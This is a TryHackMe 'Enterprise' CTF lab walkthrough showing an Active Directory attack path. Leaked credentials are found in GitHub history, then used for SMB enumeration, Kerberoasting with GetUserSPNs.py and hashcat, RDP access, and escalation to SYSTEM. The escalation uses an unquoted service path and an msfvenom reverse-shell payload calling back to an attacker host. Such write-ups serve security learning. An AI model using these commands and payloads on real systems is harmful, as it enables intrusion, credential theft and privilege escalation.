![](assets/0c21f57557475e3869f964ca40be386a36a10e4f.png)

# Enterprise - TryHackMe Walkthrough

## Overview

**Enterprise** is a Hard-rated Windows Active Directory room on TryHackMe. The scenario drops you directly into an internal corporate network where the primary target is the Domain Controller. This walkthrough covers the full attack path from initial enumeration and foothold acquisition to privilege escalation and full domain compromise[cite: 1].

### Room Details

* **Platform:** TryHackMe
* **Difficulty:** Hard
* **Estimated Time:** 120 minutes
* **Target OS:** Windows (Active Directory / Domain Controller)[cite: 1]

### Key Focus Areas

* Network and Service Enumeration
* Active Directory Exploitation
* Privilege Escalation & Lateral Movement

---________________________________________________________________________________________

Let's start by doing rustScan to see what tcp ports are available 

`rustscan  -a 10.82.186.81 -- -sV -sC`

![](assets/9d69097b823d8bb52d6066641c7b15c45918a735.png)

before we go anyway it would be better if we add the domain name to the  /etc/hosts 

`sudo nano /etc/hosts`

<img src="assets/6106464b7bb5fb63b7278dd48bd919e3d838d38a.png" title="" alt="" width="538" />

now let's get in and enumerate the available services starting with 

# http 80

![](assets/1bcc9ab9ddd6d6394a5c05ea8d7c4606ed63476c.png)

nothing in the page source 

# http 7990

![](assets/fe6eb06e035193ac00ae277a639c3453d2c1dec4.png)

here we found a note about git hub lets do a little more search about  "enterprise.thm""

![](assets/321ce7ebe2554c9fff114853795d165aa414a6b7.png)

after searching in github we found this user

![](assets/cc230f89d09452b6730c34d1c7d580ede8b9684d.png)

and in the right pannel the "people" we can see a guy called nik and it seems like he is part of the dev team in the Enterprise.thm



lets see what about him

![](assets/080f5a305d0e806169edda0b206b5170a8066610.png)

there is a repo hi ownes call "blablabla...."

and the ext of the file is ps1--> which is powershell script

![](assets/a9942800680fda3049dd1d83fe16500b4ef1b0af.png)

nothing weird right but if we understand the idea of github we know that it is a version control and it might be saving a recent version of this ps1 file 

if we pressed  history and went down to the first version and open it we can see a hugggeeee valuable info

![](assets/af10abe32bf77d99174540fefa56ef2a5007e56d.png)

we found a user and a pass let's see what can we do with them 
but before that let's check the :

# SMB protocol (445)

we can use smbclient or enum4linux and there is other tools 


ill use smbclient:

 `smbclient -L //10.82.186.81/` --> for listing the share folder

`smbclient  //10.82.186.81/Users -N` -->To user null session if available

![](assets/23a60bec80a4aa40dc9cbea7b9d9c9064ad7690e.png)

i think that am in a rabbit hole so i last checked the  `Docs`

![](assets/ce99d2a31364c77ede0dcbe4665f1345e8377657.png)found two interesting files

but but but , unfortunately they are encrypted

so i am gonna crack them using john 

![](assets/509820f291a7af70587270cc7e8024ce7178155b.png)

ill leave it  there and try use the cred we found ...

![](assets/fe72fce05408eba1651c529b6f0f38b25a4775de.png)

I tried RDP, but it didn't work. Then I asked myself: since we have valid credentials, why not enumerate accounts with registered SPNs, request their TGS tickets, and try to crack them offline?

This technique is known as **Kerberoasting**.

So, let's get into it!

 `GetUserSPNs.py lab.enterprise.thm/<USER>:<PASS> -request`

`-request` tells GetUserSPNs.py to request TGS (Ticket Granting Service) tickets for accounts with registered SPNs and output the tickets in a crackable format.

![](assets/5df38a211aa4ac3ed25c95e5e2b2175b24ce3553.png)

now let's try to crack it using Hashcat

`hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt`

![](assets/49cc69f2776b38b62c2a460116a2b100f6ba5031.png)

finalllyy...we got the service account password

now it hassss to work the rdp let's try:

`xfreerdp /u:User /p:'Password' /v:10.82.186.81 /cert:ignore /dynamic-resolution +clipboard`



![](assets/ba96da7f55b125f2fba81a9ee17e82025bdd301c.png)

our first flagggg 

now after getting our first flag we need to escalate our privl (using some missconfig ,scheduled Tasks,services availiable,Unquoted Service Paths,Weak Service Permissions,DLL Hijacking...etc)

![](assets/aa066040da3ddd50ee81c9372e510796238cb87c.png)

most of them disabled i think we may use `**winPeas**` which is automation enum for priv esc on windows

;

;

;

i already have winPEAS.bat so ill directly upload it to the lab machine if u dont download it from this link:
[PEASS-ng/winPEAS at master · peass-ng/PEASS-ng · GitHub](https://github.com/peass-ng/PEASS-ng/tree/master/winPEAS)

to upload any file  we have multiple ways one of them is python server from the attacker then wget from the victim 

`python -m http.server`

`wget http://192.168.x.x:8000/winPEAS.bat -o winpeas.bat`

![](assets/af58b1cb4a8af0831986410847afd7f7757cb4ee.png)



good work by winPEAS.bat , we found that there is "UNQUOTED SERVICE PATHS"

in zerotieroneservice

what is the unquoted.....:

When Windows tries to execute a file using an unquoted path that contains spaces, such as:

```
C:\Zero Tier One\Service.exe
```

the path should be enclosed in double quotes to prevent Windows from misinterpreting it:

```
"C:\Zero Tier One\Service.exe"
```

The problem is that, without quotes, Windows may interpret the path differently and attempt to locate an executable at alternative locations, such as:

```
C:\Zero.exeC:\Zero Tier.exeC:\Zero Tier One\Service.exe
```

If an executable is found at one of the unintended locations, it may be executed instead of the intended service executable.



![](assets/5eeedd34d4e7514f88b5f7e5911dbb1b2c35e8fa.png)

so the idea here to make the Zero.exe and then run the service and get the shell 

**Easy peasy, lemon squeezy!** 

I used msfvenom to make the payload  then transfare in the same way before , NOTE that we have to move the payload in the correct place

 `msfvenom -p windows/x64/shell/reverse_tcp -f exe LHOST=192.168.x.x LPORT=4444 -o Zero.exe` 

![](assets/d163e9e4495ad72229634c69258b28a1eca23485.png)

NOW LAST BUT NOT LEAST 

before starting the service we need to open our listener  

i'll use msfconsole

![](assets/867e86bab2de8cf0255d653f3529c8fe8980c5cb.png)

i had an issue i had to move the Zero.exe to the Zero Tier not Zero Tier One

![](assets/b559b2ad0fe79ad7b23bce994976074617103188.png)

finally we are now **nt authority\system** and we've got the flag 

![](assets/2bb752e1b046ea88f9d83b4c0cca6ed86cdd7914.png)

----------------------------

And that's it! We finally made it to NT AUTHORITY\SYSTEM and got our last flag.

What a journey! From digging through GitHub history and finding leaked credentials to Kerberoasting, and finally exploiting an Unquoted Service Path to get SYSTEM privileges.

There were a few rabbit holes and some unexpected issues along the way, but that's part of the fun.

I hope you enjoyed the walkthrough and learned something new.

Until the next one!
